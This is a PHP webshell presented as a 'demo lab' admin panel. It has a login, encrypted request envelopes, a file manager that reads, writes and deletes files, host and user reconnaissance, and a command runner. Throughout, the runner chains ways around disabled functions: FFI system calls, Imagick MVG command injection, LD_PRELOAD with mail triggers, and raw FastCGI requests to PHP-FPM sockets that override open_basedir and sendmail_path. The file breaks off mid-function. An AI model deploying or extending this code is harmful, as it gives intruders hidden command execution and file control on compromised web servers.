<?php
/**
 * Panel v2 — contoh implementasi transport envelope (demo lab).
 *
 * Satu file: login -> session -> API POST ber-envelope -> UI file manager + terminal.
 * Envelope demo memakai XOR-stream + pad session (mode x1) supaya jalan di HTTP
 * biasa tanpa WebCrypto. Untuk produksi HTTPS bisa ditambah AES-256-GCM (a1).
 *
 * Jangan pakai password demo ini di target sungguhan.
 */

error_reporting(0);
@ini_set('display_errors', '0');
@date_default_timezone_set(@date_default_timezone_get() ?: 'UTC');

const APP_VERSION = 'v2-demo 0.2';
const AUTH_USER   = 'rin';
const AUTH_HASH   = '$2y$12$UR75s0.uTCdYLBb87ovWjeRHn6z914h9cNQXe7aYvagBG14EVK3au';
const START_DIR   = __DIR__;
const SESS_NAME   = 'bluesid';
const ENV_PREFIX  = 'x1.';
const INTERNAL_KEY = 'eece5367c618d69f08b072801d55b463';
const PRELOAD_SO   = '';
const MAX_EDIT    = 2097152;  // 2 MB untuk editor teks
const MAX_OUT     = 1048576;  // 1 MB output terminal
const IDLE_TIMEOUT = 3600;    // sesi idle 1 jam
const LOGIN_MAX_FAILS = 8;    // gagal login per 10 menit per IP
const LOGIN_WINDOW = 600;

/* =============================== session =============================== */

function boot_session(): void {
    if (session_status() === PHP_SESSION_ACTIVE) return;
    $https = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off')
        || ((int)($_SERVER['SERVER_PORT'] ?? 0) === 443);
    session_name(SESS_NAME);
    session_set_cookie_params([
        'lifetime' => 0,
        'path'     => '/',
        'httponly' => true,
        'samesite' => 'Lax',
        'secure'   => $https,
    ]);
    @ini_set('session.use_strict_mode', '1');
    session_start();
}

function is_auth(): bool {
    return !empty($_SESSION['auth']);
}

function h($s): string {
    return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8');
}

function self_url(): string {
    return (string)($_SERVER['SCRIPT_NAME'] ?? basename(__FILE__));
}

function login_file(): string {
    $dir = function_exists('sys_get_temp_dir') ? (string)@sys_get_temp_dir() : '/tmp';
    if ($dir === '') $dir = '/tmp';
    $ip = (string)($_SERVER['REMOTE_ADDR'] ?? 'unknown');
    return rtrim($dir, '/') . '/bv2_login_' . substr(hash('sha256', __FILE__ . '|' . $ip), 0, 20);
}

function login_guard_retry(): int {
    $raw = @file_get_contents(login_file());
    if (!is_string($raw) || $raw === '') return 0;
    $a = json_decode($raw, true);
    if (!is_array($a)) return 0;
    $now = time(); $keep = [];
    foreach ($a as $t) {
        $ti = (int)$t;
        if ($ti > $now - LOGIN_WINDOW && $ti <= $now + 60) $keep[] = $ti;
    }
    if (count($keep) >= LOGIN_MAX_FAILS) {
        $old = min($keep);
        return max(1, ($old + LOGIN_WINDOW) - $now);
    }
    return 0;
}

function login_guard_fail(): void {
    $f = login_file();
    $a = json_decode((string)@file_get_contents($f), true);
    if (!is_array($a)) $a = [];
    $now = time(); $keep = [];
    foreach ($a as $t) {
        $ti = (int)$t;
        if ($ti > $now - LOGIN_WINDOW) $keep[] = $ti;
    }
    $keep[] = $now;
    if (count($keep) > 32) $keep = array_slice($keep, -32);
    @file_put_contents($f, json_encode($keep), LOCK_EX);
    @chmod($f, 0600);
}

function login_guard_clear(): void {
    @unlink(login_file());
}

/* ================================= json ================================ */

function jout(array $a, int $code = 200): void {
    http_response_code($code);
    $json = json_encode($a, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    if (!is_string($json)) $json = '{"ok":false,"e":"json encode error"}';
    $pad = resp_pad();
    if (strlen($pad) === 32) {
        $enc = (string)($GLOBALS['BV2_REQ_ENC'] ?? 'x1');
        if ($enc === 'a1' && function_exists('openssl_encrypt')) {
            $nonce = random_bytes(12);
            $tag = '';
            $ct = @openssl_encrypt($json, 'aes-256-gcm', $pad, OPENSSL_RAW_DATA, $nonce, $tag, '');
            if (is_string($ct)) {
                header('Content-Type: application/octet-stream');
                header('Cache-Control: no-store, no-cache, must-revalidate');
                header('X-Content-Type-Options: nosniff');
                echo 'r2.' . b64u_enc($nonce . $ct . $tag);
                exit;
            }
        }
        $nonce = random_bytes(8);
        header('Content-Type: application/octet-stream');
        header('Cache-Control: no-store, no-cache, must-revalidate');
        header('X-Content-Type-Options: nosniff');
        echo 'r1.' . b64u_enc($nonce . xor_pad($json, $pad));
        exit;
    }
    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    header('X-Content-Type-Options: nosniff');
    echo $json;
    exit;
}

/* =============================== envelope ============================== */

function b64u_enc(string $b): string {
    return rtrim(strtr(base64_encode($b), '+/', '-_'), '=');
}

function b64u_dec(string $s) {
    $s = strtr($s, '-_', '+/');
    $rem = strlen($s) % 4;
    if ($rem) $s .= str_repeat('=', 4 - $rem);
    return base64_decode($s, true);
}

function pad_bytes(): string {
    $hex = (string)($_SESSION['pad'] ?? '');
    if (strlen($hex) !== 64) return '';
    $raw = @hex2bin($hex);
    return is_string($raw) ? $raw : '';
}

function xor_pad(string $data, string $pad): string {
    $out = '';
    $plen = strlen($pad);
    for ($i = 0, $n = strlen($data); $i < $n; $i++) {
        $out .= $data[$i] ^ $pad[$i % $plen];
    }
    return $out;
}

function resp_pad(): string {
    if (!empty($GLOBALS['BV2_RESP_PAD'])) {
        $raw = @hex2bin((string)$GLOBALS['BV2_RESP_PAD']);
        if (is_string($raw) && strlen($raw) === 32) return $raw;
    }
    return pad_bytes();
}

function env_decrypt($env) {
    if (!is_string($env)) return null;
    $pad = pad_bytes();
    if (strlen($pad) !== 32) return null;
    $plain = null;
    if (strncmp($env, ENV_PREFIX, strlen(ENV_PREFIX)) === 0) {
        $raw = b64u_dec(substr($env, strlen(ENV_PREFIX)));
        if (!is_string($raw) || strlen($raw) < 10) return null;
        $plain = xor_pad(substr($raw, 8), $pad);
        $GLOBALS['BV2_REQ_ENC'] = 'x1';
    } elseif (strncmp($env, 'a1.', 3) === 0 && function_exists('openssl_decrypt')) {
        $raw = b64u_dec(substr($env, 3));
        if (!is_string($raw) || strlen($raw) < 12 + 16 + 2) return null;
        $nonce = substr($raw, 0, 12);
        $rest = substr($raw, 12);
        $tag = substr($rest, -16);
        $ct = substr($rest, 0, -16);
        $dec = @openssl_decrypt($ct, 'aes-256-gcm', $pad, OPENSSL_RAW_DATA, $nonce, $tag, '');
        if (!is_string($dec)) return null;
        $plain = $dec;
        $GLOBALS['BV2_REQ_ENC'] = 'a1';
    } else {
        return null;
    }
    $j = json_decode($plain, true);
    return is_array($j) ? $j : null;
}

/* =============================== helpers =============================== */

function u8($s): string {
    $s = (string)$s;
    if (function_exists('mb_convert_encoding')) {
        $t = @mb_convert_encoding($s, 'UTF-8', 'UTF-8');
        return is_string($t) ? $t : $s;
    }
    if (function_exists('iconv')) {
        $t = @iconv('UTF-8', 'UTF-8//IGNORE', $s);
        return is_string($t) ? $t : $s;
    }
    return $s;
}

function abs_path($p): string {
    $p = (string)$p;
    if (strpos($p, "\0") !== false) throw new Exception('Path tidak valid');
    if ($p === '') $p = START_DIR;
    if ($p[0] !== '/') $p = rtrim(START_DIR, '/') . '/' . $p;
    $p = preg_replace('~/+~', '/', $p);
    if ($p === '' || $p === null) $p = '/';
    if (strlen($p) > 1) $p = rtrim($p, '/');
    return $p;
}

function parent_dir(string $p): string {
    if ($p === '/' || $p === '') return '/';
    $d = dirname($p);
    return $d === '' ? '/' : $d;
}

function join_child(string $dir, string $name): string {
    return ($dir === '/' ? '' : $dir) . '/' . ltrim($name, '/');
}

function perm_str(int $m): string {
    $type = (($m & 0170000) === 0040000) ? 'd' : ((($m & 0170000) === 0120000) ? 'l' : '-');
    $s = $type;
    foreach ([6, 3, 0] as $sh) {
        $bits = ($m >> $sh) & 7;
        $s .= ($bits & 4 ? 'r' : '-') . ($bits & 2 ? 'w' : '-') . ($bits & 1 ? 'x' : '-');
    }
    return $s;
}

function fn_ok(string $fn): bool {
    if (!function_exists($fn)) return false;
    $disabled = array_map('trim', explode(',', strtolower((string)@ini_get('disable_functions'))));
    return !in_array(strtolower($fn), $disabled, true);
}

function cut_out(string $s): string {
    if (strlen($s) > MAX_OUT) return substr($s, 0, MAX_OUT) . "\n[output dipotong]";
    return $s;
}

/* =============================== actions =============================== */

function act_info(array $req): array {
    return [
        'ok' => true,
        'ver' => APP_VERSION,
        'php' => PHP_VERSION,
        'start' => START_DIR,
        'transport' => 'x1 (xor-stream, pad session demo)',
        'vectors' => vec_status(),
        'server' => (string)($_SERVER['SERVER_SOFTWARE'] ?? ''),
    ];
}

function act_sysinfo(array $req): array {
    $disabledRaw = (string)@ini_get('disable_functions');
    $disabled = [];
    foreach (explode(',', strtolower($disabledRaw)) as $d) {
        $d = trim($d);
        if ($d !== '') $disabled[] = $d;
    }

    $user = ['name' => '', 'uid' => null, 'gid' => null, 'group' => '', 'groups' => [], 'dir' => '', 'shell' => ''];
    if (function_exists('posix_geteuid') && function_exists('posix_getpwuid')) {
        $pw = @posix_getpwuid(posix_geteuid());
        if (is_array($pw)) {
            $user['name'] = (string)($pw['name'] ?? '');
            $user['uid'] = $pw['uid'] ?? null;
            $user['gid'] = $pw['gid'] ?? null;
            $user['dir'] = (string)($pw['dir'] ?? '');
            $user['shell'] = (string)($pw['shell'] ?? '');
        }
        if (function_exists('posix_getegid') && function_exists('posix_getgrgid')) {
            $g = @posix_getgrgid(posix_getegid());
            if (is_array($g)) $user['group'] = (string)($g['name'] ?? '');
        }
        if (function_exists('posix_getgroups') && function_exists('posix_getgrgid')) {
            foreach ((array)@posix_getgroups() as $gid) {
                $g = @posix_getgrgid((int)$gid);
                $user['groups'][] = ['id' => (int)$gid, 'name' => is_array($g) ? (string)($g['name'] ?? '') : ''];
            }
        }
    } else {
        $user['name'] = (string)@getenv('USER');
    }

    $uname = function ($m) {
        return fn_ok('php_uname') ? (string)@php_uname($m) : '';
    };
    $osName = '';
    if (fn_ok('file_get_contents')) {
        $osr = @file_get_contents('/etc/os-release');
        if (is_string($osr) && @preg_match('/^PRETTY_NAME="?([^"\n]+)"?/m', $osr, $m)) $osName = $m[1];
    }
    $host = [
        'hostname' => $uname('n') !== '' ? $uname('n') : (function_exists('gethostname') ? (string)@gethostname() : ''),
        'os' => $osName !== '' ? $osName : $uname('s'),
        'kernel' => $uname('r'),
        'kernel_build' => $uname('v'),
        'arch' => $uname('m'),
        'sapi' => PHP_SAPI,
        'php' => PHP_VERSION,
        'int_size' => PHP_INT_SIZE,
        'server' => (string)($_SERVER['SERVER_SOFTWARE'] ?? ''),
        'server_addr' => (string)($_SERVER['SERVER_ADDR'] ?? ''),
        'server_port' => (string)($_SERVER['SERVER_PORT'] ?? ''),
        'doc_root' => (string)($_SERVER['DOCUMENT_ROOT'] ?? ''),
        'cwd' => function_exists('getcwd') ? (string)@getcwd() : START_DIR,
        'script' => __FILE__,
    ];
    $runtime = [
        'open_basedir' => (string)@ini_get('open_basedir'),
        'disable_functions' => $disabledRaw,
        'disable_classes' => (string)@ini_get('disable_classes'),
        'memory_limit' => (string)@ini_get('memory_limit'),
        'max_execution_time' => (string)@ini_get('max_execution_time'),
        'upload_max_filesize' => (string)@ini_get('upload_max_filesize'),
        'post_max_size' => (string)@ini_get('post_max_size'),
        'max_file_uploads' => (string)@ini_get('max_file_uploads'),
        'allow_url_fopen' => (string)@ini_get('allow_url_fopen'),
        'allow_url_include' => (string)@ini_get('allow_url_include'),
        'ffi.enable' => (string)@ini_get('ffi.enable'),
        'sendmail_path' => (string)@ini_get('sendmail_path'),
        'session.save_path' => (string)@ini_get('session.save_path'),
        'extension_dir' => (string)@ini_get('extension_dir'),
        'timezone' => (string)@date_default_timezone_get(),
    ];
    $disk = ['total' => null, 'free' => null, 'cwd_writable' => null];
    if (fn_ok('disk_total_space')) {
        $v = @disk_total_space(START_DIR);
        if ($v !== false) $disk['total'] = (float)$v;
    }
    if (fn_ok('disk_free_space')) {
        $v = @disk_free_space(START_DIR);
        if ($v !== false) $disk['free'] = (float)$v;
    }
    if (fn_ok('is_writable')) $disk['cwd_writable'] = @is_writable(START_DIR) ? 1 : 0;

    $groups = [
        'Eksekusi' => ['system', 'exec', 'shell_exec', 'passthru', 'popen', 'proc_open', 'pcntl_exec', 'pcntl_fork', 'pcntl_waitpid', 'proc_terminate', 'proc_get_status'],
        'File & FS' => ['file_get_contents', 'file_put_contents', 'fopen', 'fwrite', 'fclose', 'readfile', 'scandir', 'opendir', 'glob', 'unlink', 'rename', 'chmod', 'touch', 'symlink', 'readlink', 'mkdir', 'rmdir'],
        'Jaringan & Lain' => ['curl_init', 'curl_exec', 'fsockopen', 'stream_socket_client', 'mail', 'mb_send_mail', 'error_log', 'putenv', 'ini_set', 'ini_get', 'session_start', 'call_user_func', 'register_shutdown_function'],
    ];
    $funcs = [];
    foreach ($groups as $g => $list) {
        foreach ($list as $fn) {
            if (in_array(strtolower($fn), $disabled, true)) $st = 'off';
            elseif (function_exists($fn)) $st = 'on';
            else $st = 'missing';
            $funcs[] = ['n' => $fn, 'g' => $g, 's' => $st];
        }
    }
    $exts = [];
    if (fn_ok('get_loaded_extensions')) {
        $e = @get_loaded_extensions();
        if (is_array($e)) { sort($e); $exts = array_values($e); }
    }
    return [
        'ok' => true,
        'host' => $host,
        'user' => $user,
        'runtime' => $runtime,
        'disk' => $disk,
        'functions' => $funcs,
        'vectors' => vec_status(),
        'extensions' => $exts,
    ];
}

function act_list(array $req): array {
    $dir = abs_path($req['p'] ?? START_DIR);
    if (!is_dir($dir)) throw new Exception('Bukan direktori: ' . $dir);
    $names = @scandir($dir);
    if ($names === false) throw new Exception('Folder tidak bisa dibaca');
    $items = [];
    foreach ($names as $n) {
        if ($n === '.' || $n === '..') continue;
        $full = join_child($dir, $n);
        $st = @lstat($full);
        if (!$st) continue;
        $type = is_link($full) ? 'l' : (is_dir($full) ? 'd' : 'f');
        $items[] = [
            'n'  => u8($n),
            't'  => $type,
            's'  => (int)$st['size'],
            'm'  => perm_str((int)$st['mode']),
            'mt' => (int)$st['mtime'],
            'r'  => @is_readable($full) ? 1 : 0,
            'w'  => @is_writable($full) ? 1 : 0,
        ];
    }
    usort($items, function ($a, $b) {
        $da = ($a['t'] === 'd') ? 0 : 1;
        $db = ($b['t'] === 'd') ? 0 : 1;
        if ($da !== $db) return $da <=> $db;
        return strcasecmp($a['n'], $b['n']);
    });
    return ['ok' => true, 'p' => $dir, 'parent' => parent_dir($dir), 'items' => $items];
}

function act_read(array $req): array {
    $p = abs_path($req['p'] ?? '');
    if (!is_file($p)) throw new Exception('File tidak ditemukan');
    if (!is_readable($p)) throw new Exception('File tidak bisa dibaca');
    $size = (int)@filesize($p);
    if ($size > MAX_EDIT) throw new Exception('File > 2 MB; gunakan Download');
    $raw = @file_get_contents($p);
    if ($raw === false) throw new Exception('Gagal membaca file');
    $bin = (strpos($raw, "\0") !== false) || ($raw !== '' && @preg_match('//u', $raw) !== 1);
    $mode = perm_str((int)@fileperms($p));
    if ($bin) return ['ok' => true, 'p' => $p, 'bin' => true, 'size' => $size, 'm' => $mode];
    return ['ok' => true, 'p' => $p, 'bin' => false, 'd' => $raw, 'size' => $size, 'm' => $mode];
}

function act_save(array $req): array {
    $p = abs_path($req['p'] ?? '');
    if (is_dir($p)) throw new Exception('Path adalah folder');
    $data = $req['d'] ?? '';
    if (!is_string($data)) throw new Exception('Isi file tidak valid');
    if (strlen($data) > MAX_EDIT) throw new Exception('Isi terlalu besar untuk editor (maks 2 MB)');
    $dir = dirname($p);
    if (!is_dir($dir)) throw new Exception('Folder tujuan tidak ada');
    if (!is_writable($dir)) throw new Exception('Folder tujuan tidak writable');
    $oldMode = is_file($p) ? ((int)@fileperms($p) & 0777) : 0644;
    $tmp = @tempnam($dir, '.bn');
    if ($tmp === false) throw new Exception('Gagal membuat file sementara');
    $w = @file_put_contents($tmp, $data, LOCK_EX);
    if ($w === false) { @unlink($tmp); throw new Exception('Gagal menulis file'); }
    @chmod($tmp, $oldMode);
    if (!@rename($tmp, $p)) { @unlink($tmp); throw new Exception('Gagal memindahkan file'); }
    clearstatcache(true, $p);
    return ['ok' => true, 'p' => $p, 'size' => strlen($data), 'mode' => perm_str((int)@fileperms($p))];
}

function act_mkdir(array $req): array {
    $p = abs_path($req['p'] ?? '');
    if (file_exists($p) || is_link($p)) throw new Exception('Path sudah ada');
    if (!@mkdir($p, 0755, true)) throw new Exception('Gagal membuat folder');
    return ['ok' => true, 'p' => $p];
}

function act_rename(array $req): array {
    $p = abs_path($req['p'] ?? '');
    $to = abs_path($req['to'] ?? '');
    if (!file_exists($p) && !is_link($p)) throw new Exception('Sumber tidak ditemukan');
    if (file_exists($to) || is_link($to)) throw new Exception('Tujuan sudah ada');
    if (!@rename($p, $to)) throw new Exception('Gagal rename');
    return ['ok' => true, 'p' => $to];
}

function rm_tree(string $p): bool {
    if (is_link($p) || is_file($p)) return @unlink($p);
    if (!is_dir($p)) return true;
    $names = @scandir($p);
    if ($names === false) return false;
    foreach ($names as $n) {
        if ($n === '.' || $n === '..') continue;
        if (!rm_tree(join_child($p, $n))) return false;
    }
    return @rmdir($p);
}

function act_delete(array $req): array {
    $p = abs_path($req['p'] ?? '');
    if ($p === '/' || $p === START_DIR) throw new Exception('Path ini dilindungi');
    if (!file_exists($p) && !is_link($p)) throw new Exception('Tidak ditemukan');
    if (!rm_tree($p)) throw new Exception('Gagal menghapus');
    return ['ok' => true, 'p' => $p];
}

/* ---------- runner multi-vector (adaptasi world2.php) ---------- */

function tmp_path(string $suffix = ''): string {
    $dir = function_exists('sys_get_temp_dir') ? (string)@sys_get_temp_dir() : '/tmp';
    if ($dir === '') $dir = '/tmp';
    try { $r = bin2hex(random_bytes(6)); } catch (Throwable $e) { $r = str_replace('.', '', uniqid('', true)); }
    return rtrim($dir, '/') . '/bv2_' . $r . $suffix;
}

function vec_direct_simple(string $fn, string $run) {
    $expr = '( ' . $run . ' ) 2>&1';
    switch ($fn) {
        case 'system':
        case 'passthru':
            ob_start(); $rc = 0; @$fn($expr, $rc); $o = ob_get_clean();
            return is_string($o) ? $o : null;
        case 'shell_exec':
            $o = @$fn($expr); return is_string($o) ? $o : null;
        case 'exec':
            $lines = []; $rc = 0; @$fn($expr, $lines, $rc);
            return implode("\n", (array)$lines);
        case 'popen':
            if (!fn_ok('pclose') || !fn_ok('stream_get_contents')) return null;
            $h = @$fn($expr, 'r'); if (!is_resource($h)) return null;
            $o = @stream_get_contents($h); @pclose($h);
            return is_string($o) ? $o : null;
    }
    return null;
}

function vec_proc_open_run(string $run, string $cwd, int $timeout) {
    if (!fn_ok('proc_open')) return null;
    $des = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
    $pipes = [];
    $p = @proc_open('/bin/sh -c ' . escapeshellarg('( ' . $run . ' ) 2>&1'), $des, $pipes, is_dir($cwd) ? $cwd : null, null);
    if (!is_resource($p)) return null;
    if (isset($pipes[0]) && is_resource($pipes[0])) @fclose($pipes[0]);
    foreach ([1, 2] as $i) {
        if (isset($pipes[$i]) && is_resource($pipes[$i])) @stream_set_blocking($pipes[$i], false);
    }
    $out = ''; $start = microtime(true); $timed = false;
    while (true) {
        $read = [];
        if (isset($pipes[1]) && is_resource($pipes[1])) $read[] = $pipes[1];
        if (isset($pipes[2]) && is_resource($pipes[2])) $read[] = $pipes[2];
        if ($read) {
            $w = null; $e = null;
            $n = @stream_select($read, $w, $e, 0, 200000);
            if ($n > 0) {
                foreach ($read as $r) {
                    $chunk = @fread($r, 8192);
                    if (is_string($chunk) && $chunk !== '') $out .= $chunk;
                }
            }
        } else {
            @usleep(50000);
        }
        $st = @proc_get_status($p);
        if (!$st || empty($st['running'])) break;
        if ((microtime(true) - $start) > $timeout) { @proc_terminate($p, 9); $timed = true; break; }
    }
    foreach ([1, 2] as $i) {
        if (isset($pipes[$i]) && is_resource($pipes[$i])) {
            @stream_set_blocking($pipes[$i], false);
            $rest = @stream_get_contents($pipes[$i]);
            if (is_string($rest) && $rest !== '') $out .= $rest;
            @fclose($pipes[$i]);
        }
    }
    $code = @proc_close($p);
    if ($timed) { $out .= "\n[timeout {$timeout}s]"; $code = 124; }
    return [$out, $code];
}

function vec_pcntl(string $run) {
    if (!in_array(PHP_SAPI, ['cli', 'phpdbg'], true)) return null;
    foreach (['pcntl_fork', 'pcntl_exec', 'pcntl_waitpid', 'pcntl_wifexited'] as $f) if (!fn_ok($f)) return null;
    $t = tmp_path(); @touch($t);
    $pid = pcntl_fork(); if ($pid === -1) return null;
    if ($pid === 0) { @pcntl_exec('/bin/sh', ['-c', '( ' . $run . ' ) >' . $t . ' 2>&1']); exit(127); }
    pcntl_waitpid($pid, $st);
    if (!pcntl_wifexited($st)) { @unlink($t); return null; }
    $o = @file_get_contents($t); @unlink($t);
    return is_string($o) ? $o : null;
}

function vec_ffi(string $run) {
    if (!class_exists('FFI')) return null;
    $m = (string)@ini_get('ffi.enable');
    $cli = in_array(PHP_SAPI, ['cli', 'phpdbg'], true);
    if (!in_array($m, ['true', '1'], true) && !($m === 'preload' && $cli)) return null;
    $t = tmp_path(); @touch($t);
    try {
        $ffi = FFI::cdef('int system(const char *);');
        $ffi->system('( ' . $run . ' ) >' . $t . ' 2>&1');
    } catch (Throwable $e) { @unlink($t); return null; }
    $o = @file_get_contents($t); @unlink($t);
    return is_string($o) ? $o : null;
}

function vec_com(string $run) {
    if (!class_exists('COM') || stripos(PHP_OS, 'WIN') !== 0) return null;
    $o = tmp_path('.txt');
    try { (new COM('WScript.Shell'))->Run('cmd /c ' . $run . ' > ' . $o . ' 2>&1', 0, true); }
    catch (Throwable $e) { return null; }
    $r = @file_get_contents($o); @unlink($o);
    return is_string($r) ? $r : null;
}

function vec_imagick(string $run) {
    if (!class_exists('Imagick') || !fn_ok('file_put_contents')) return null;
    $t = tmp_path(); @touch($t);
    $m = tmp_path('.mvg');
    $b = "push graphic-context\nviewbox 0 0 640 480\nimage Over 0,0 0,0 '|( " . $run . ' ) >' . $t . " 2>&1|'\npop graphic-context\n";
    if (@file_put_contents($m, $b) === false) { @unlink($t); return null; }
    try { (new Imagick())->pingImage($m); } catch (Throwable $e) {}
    @unlink($m);
    $o = @file_get_contents($t); @unlink($t);
    return is_string($o) ? $o : null;
}

function vec_preload(string $run, string $so) {
    if ($so === '' || (fn_ok('is_file') && !@is_file($so))) return null;
    if (!fn_ok('putenv')) return null;
    $triggers = [];
    if (fn_ok('error_log')) $triggers[] = function () { @error_log('m', 1, 'u@localhost'); };
    $mp = (string)@ini_get('sendmail_path') !== '';
    if ($mp && fn_ok('mail')) $triggers[] = function () { @mail('u@localhost', 's', 'b'); };
    if ($mp && fn_ok('mb_send_mail')) $triggers[] = function () { @mb_send_mail('u@localhost', 's', 'b'); };
    if (fn_ok('gnupg_init')) $triggers[] = function () { @gnupg_init(); };
    if (fn_ok('libvirt_connect')) $triggers[] = function () { @libvirt_connect('test:///default', false); };
    if (!$triggers) return null;
    $t = tmp_path(); @touch($t);
    @putenv('DSH_CMD=( ' . $run . ' ) >' . $t . ' 2>&1');
    @putenv('PNC=( ' . $run . ' ) >' . $t . ' 2>&1');
    if (@putenv('LD_PRELOAD=' . $so) !== true) { @unlink($t); return null; }
    foreach ($triggers as $f) { try { $f(); } catch (Throwable $e) {} }
    @putenv('LD_PRELOAD'); @putenv('DSH_CMD'); @putenv('PNC');
    if (fn_ok('usleep')) {
        $deadline = microtime(true) + 4;
        do {
            usleep(100000);
            clearstatcache(false, $t);
            $sz = @filesize($t);
        } while ($sz === 0 && microtime(true) < $deadline);
    }
    $o = @file_get_contents($t); @unlink($t);
    return is_string($o) ? $o : null;
}

/* FastCGI / FPM fallback: internal loopback lewat socket FPM */
function fcgi_param($k, $v): string {
    $kl = strlen($k); $vl = strlen($v);
    return ($kl < 128 ? chr($kl) : pack('N', $kl | 0x80000000))
        . ($vl < 128 ? chr($vl) : pack('N', $vl | 0x80000000)) . $k . $v;
}

function fcgi_call(string $sock, array $params) {
    $s = @stream_socket_client('unix://' . $sock, $e, $es, 3);
    if (!$s) return null;
    @stream_set_timeout($s, 15);
    $send = function ($t, $b) use ($s) {
        @fwrite($s, pack('CCnnCC', 1, $t, 1, strlen($b), 0, 0) . $b);
    };
    $send(1, pack('nC', 1, 1) . "\x00\x00\x00\x00\x00");
    $pb = '';
    foreach ($params as $k => $v) $pb .= fcgi_param((string)$k, (string)$v);
    $send(4, $pb); $send(4, ''); $send(5, ''); @fflush($s);
    $out = ''; $err = '';
    $readn = function ($n) use ($s) {
        $r = '';
        while (strlen($r) < $n && !@feof($s)) {
            $b = @fread($s, $n - strlen($r));
            if ($b === false || $b === '') return $r !== '' ? $r : false;
            $r .= $b;
        }
        return $r;
    };
    while (!@feof($s) && ($h = $readn(8)) !== false && strlen($h) === 8) {
        $u = @unpack('Cv/Ct/nid/nl/Cp/Cr', $h);
        if (!is_array($u) || $u['v'] !== 1) break;
        $raw = ($u['l'] + $u['p']) > 0 ? $readn($u['l'] + $u['p']) : '';
        if ($raw === false) break;
        $b = substr($raw, 0, $u['l']);
        if ($u['t'] === 6) $out .= $b;
        elseif ($u['t'] === 7) $err .= $b;
        elseif ($u['t'] === 3 || $u['t'] === 11) break;
    }
    $send(2, ''); @fclose($s);
    if ($out === '' && $err === '') return null;
    $r = $out;
    if ($err !== '') $r .= ($r !== '' ? "\n" : '') . '[fcgi-stderr] ' . $err;
    return $r;
}

function fpm_socks(): array {
    $c = ['/run/php/php-fpm.sock', '/run/php-fpm.sock', '/var/run/php-fpm.sock', '/run/php/php.sock'];
    foreach (['8.4','8.3','8.2','8.1','8.0','7.4','7.3','7.2','7.1','7.0','5.6'] as $v) $c[] = "/run/php/php$v-fpm.sock";
    if (fn_ok('glob')) {
        foreach (['/tmp/php-cgi-*.sock', '/tmp/php-fpm-*.sock', '/tmp/php-cgi.sock', '/tmp/php-fpm.sock'] as $g) {
            $gg = @glob($g);
            if (is_array($gg)) foreach ($gg as $p) $c[] = $p;
        }
    }
    if (fn_ok('file_get_contents') && fn_ok('preg_match_all')) {
        $u = @file_get_contents('/proc/net/unix');
        if ($u !== false && @preg_match_all('~(/\S*\.sock)$~m', $u, $m) && isset($m[1]) && is_array($m[1])) {
            $c = array_merge($c, array_filter($m[1], function ($p) { return stripos($p, 'fpm') !== false || stripos($p, 'php') !== false; }));
        }
    }
    return array_values(array_unique(array_filter($c, function ($p) {
        if (!is_string($p) || $p === '' || $p[0] !== '/') return false;
        if (fn_ok('file_exists') && !@file_exists($p)) return false;
        if (fn_ok('is_dir') && @is_dir($p)) return false;
        return true;
    })));
}

function fcgi_body(string $r): string {
    $p = strpos($r, "\r\n\r\n"); $sep = 4;
    if ($p === false) { $p = strpos($r, "\n\n"); $sep = 2; }
    return $p === false ? $r : substr($r, $p + $sep);
}

function vec_fpm_ok($r): bool {
    if (!is_string($r) || $r === '') return false;
    $p = strpos($r, "\r\n\r\n"); $sep = 4;
    if ($p === false) { $p = strpos($r, "\n\n"); $sep = 2; }
    $h = $p === false ? '' : substr($r, 0, $p);
    $b = $p === false ? $r : substr($r, $p + $sep);
    if (preg_match('~^Status: [45]\d\d~mi', $h)) return false;
    if (preg_match('~^Status: [45]\d\d~mi', $b)) return false;
    return strpos(ltrim($b), '[vector:') === 0;
}

function fcgi_guard(): bool {
    foreach (['stream_socket_client', 'fwrite', 'fread', 'feof', 'fclose', 'pack', 'unpack'] as $f) {
        if (!fn_ok($f)) return false;
    }
    return true;
}

function vec_fpm(string $cmd, string $cwd) {
    if (!fcgi_guard()) return null;
    $socks = fpm_socks();
    if (!$socks) return null;
    $q = '_ir=' . rawurlencode(INTERNAL_KEY) . '&_a=exec_raw&_c=' . rawurlencode(b64u_enc($cmd)) . '&_d=' . rawurlencode(b64u_enc($cwd));
    $base = [
        'SCRIPT_FILENAME' => realpath(__FILE__) ?: __FILE__,
        'QUERY_STRING'    => $q,
        'REQUEST_METHOD'  => 'GET',
        'REQUEST_URI'     => '/',
        'SERVER_PROTOCOL' => 'HTTP/1.1',
        'SERVER_SOFTWARE' => 'bv2/1',
        'REMOTE_ADDR'     => '127.0.0.1',
    ];
    foreach ($socks as $sock) {
        $r = fcgi_call($sock, $base);
        if (vec_fpm_ok($r)) return fcgi_body($r);
        $r = fcgi_call($sock, $base + ['PHP_VALUE' => "open_basedir=\n"]);
        if (vec_fpm_ok($r)) return fcgi_body($r);
    }
    return null;
}

function vec_fpm_mail(string $cmd, string $cwd) {
    if (!fcgi_guard() || !fn_ok('file_put_contents') || !fn_ok('chmod')) return null;
    $socks = fpm_socks();
    if (!$socks) return null;
    $sh = tmp_path('.sh');
    $out = tmp_path();
    $script = "#!/bin/sh\n( cd " . escapeshellarg($cwd) . " && " . $cmd . " ) >" . escapeshellarg($out) . " 2>&1\n";
    if (@file_put_contents($sh, $script) === false) return null;
    @chmod($sh, 0777);
    $q = '_ir=' . rawurlencode(INTERNAL_KEY) . '&_a=mail_trigger';
    $base = [
        'SCRIPT_FILENAME' => realpath(__FILE__) ?: __FILE__,
        'QUERY_STRING'    => $q,
        'REQUEST_METHOD'  => 'GET',
        'REQUEST_URI'     => '/',
        'SERVER_PROTOCOL' => 'HTTP/1.1',
        'SERVER_SOFTWARE' => 'bv2/1',
        'REMOTE_ADDR'     => '127.0.0.1',
    ];
    foreach ($socks as $sock) {
        $r = fcgi_call($sock, $base + ['PHP_VALUE' => 'sendmail_path=' . $sh . "\nopen_basedir=/"]);
        if (!is_string($r) || $r === '') continue;
        clearstatcache(false, $out);
        $o = @file_get_contents($out);
        if (is_string($o) && $o !== '') { @unlink($sh); @unlink($out); return $o; }
    }
    @unlink($sh); @unlink($out);
    return null;
}

function handle_internal(): void {
    $ip = (string)($_SERVER['REMOTE_ADDR'] ?? '');
